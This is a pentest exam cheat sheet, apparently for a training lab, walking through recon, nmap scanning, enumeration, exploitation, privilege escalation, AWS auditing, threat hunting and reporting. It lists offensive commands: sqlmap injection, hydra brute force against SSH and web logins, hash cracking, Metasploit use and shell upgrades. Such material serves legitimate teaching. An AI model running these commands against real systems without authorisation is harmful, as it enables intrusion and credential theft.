# Exam Day Cheat Sheet — End-to-End Methodology

The order almost every practical exam rewards: **Recon → Scan → Enumerate → Exploit → Post-exploit → Report.** Narrate what you do and why; examiners mark method, not luck.

---

## 1. Recon (passive first, then active)
```bash
# Passive subdomains
subfinder -d TARGET -silent | tee subs.txt
amass enum -passive -d TARGET | anew subs.txt
curl -s "https://crt.sh/?q=%25.TARGET&output=json" | jq -r '.[].name_value' | sed 's/\*\.//' | anew subs.txt
# Which resolve / which are live web
dnsx -l subs.txt -silent -a -resp
httpx -l subs.txt -silent -sc -title -tech-detect -o live.txt
# Fingerprint
whatweb https://TARGET ; wafw00f https://TARGET
```
**Passive** = no packets to target (crt.sh, subfinder). **Active** = you touch it (httpx, nmap).

## 2. Scan (nmap)
```bash
nmap -sn 10.0.0.0/24                       # host discovery (ping sweep)
sudo nmap -p- --min-rate 2000 TARGET -oN all.txt   # all TCP ports, fast
sudo nmap -sV -sC -p <ports> TARGET -oN svc.txt    # versions + default scripts
sudo nmap -sU --top-ports 20 TARGET                # UDP
```
Flags: `-sS` SYN/stealth · `-sT` connect · `-sV` version · `-sC` default scripts · `-A` aggressive · `-Pn` skip ping · `-O` OS.
Subnets: /24=254 hosts · /25=126 · /26=62 · /27=30 · /28=14 · /29=6 · /30=2.

## 3. Enumerate by service
```bash
# Web dirs
gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt
feroxbuster -u http://TARGET ; ffuf -u http://TARGET/FUZZ -w <wordlist>
nikto -h http://TARGET
# SMB (139/445)
enum4linux-ng -A TARGET ; smbclient -L //TARGET -N ; smbmap -H TARGET
# FTP(21) anonymous? ; check version for known CVEs
searchsploit <service version>
```

## 4. Exploit
```bash
# Web
sqlmap -u "http://TARGET/page?id=1" --batch --dbs      # SQLi
wpscan --url http://TARGET --enumerate u,vp            # WordPress users+vuln plugins
# Metasploit
msfconsole -q
search <service> ; use <module> ; set RHOSTS TARGET ; set LHOST <you> ; run
# Password attacks
hydra -l admin -P /usr/share/wordlists/rockyou.txt TARGET http-post-form "..."
hydra -l user -P rockyou.txt ssh://TARGET
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
hashcat -m 0 hash.txt rockyou.txt        # -m 0 MD5, 100 SHA1, 1400 SHA256, 1800 sha512crypt
```

## 5. Post-exploitation
```bash
# Upgrade shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Linux privesc leads
id; sudo -l; find / -perm -4000 -type f 2>/dev/null; uname -a
# Windows (via evil-winrm / after creds)
evil-winrm -i TARGET -u USER -p PASS
```

## 6. Web/API top bugs (OWASP)
SQLi · XSS · IDOR/BOLA (change an id, get someone else's data) · broken auth (JWT none-alg, weak secret) · mass assignment (send extra fields like `"isAdmin":true`) · SSRF (make server fetch a URL you control) · security misconfig.
API test targets: VAmPI `:5000`, crAPI. Proxy through **Burp** (`localhost:8080`).

## 7. Cloud (AWS)
```bash
aws sts get-caller-identity
scout aws                          # ScoutSuite audit -> HTML report
prowler aws                        # CIS checks
# pacu = AWS exploitation framework
```
Classic findings: public S3 bucket, over-permissive IAM, open security group, no MFA.

## 8. Blue team / Threat hunting
- **Sysmon** logs process/network/file events → Event Viewer or Velociraptor.
- Velociraptor query: `SELECT * FROM parse_evtx(filename='...Sysmon%4Operational.evtx')`.
- Wireshark/tshark: `tshark -r file.pcap -Y 'http.request.method==POST'` to find cleartext creds.

## 9. Report (always)
Per finding: **Title · Severity (CVSS) · Affected asset · Description · Steps to reproduce · Evidence (screenshot/output) · Impact · Remediation.**

---
### Lab quick ref
`./lab.sh ssh` · `./lab.sh tunnel` (DVWA 8081, Juice 3000, VAmPI 5000, WP 8082) · `./lab.sh win-rdp` · targets on `172.30.0.0/24`, Metasploitable `.20` · `./lab.sh up` if SSH times out (IP changed).
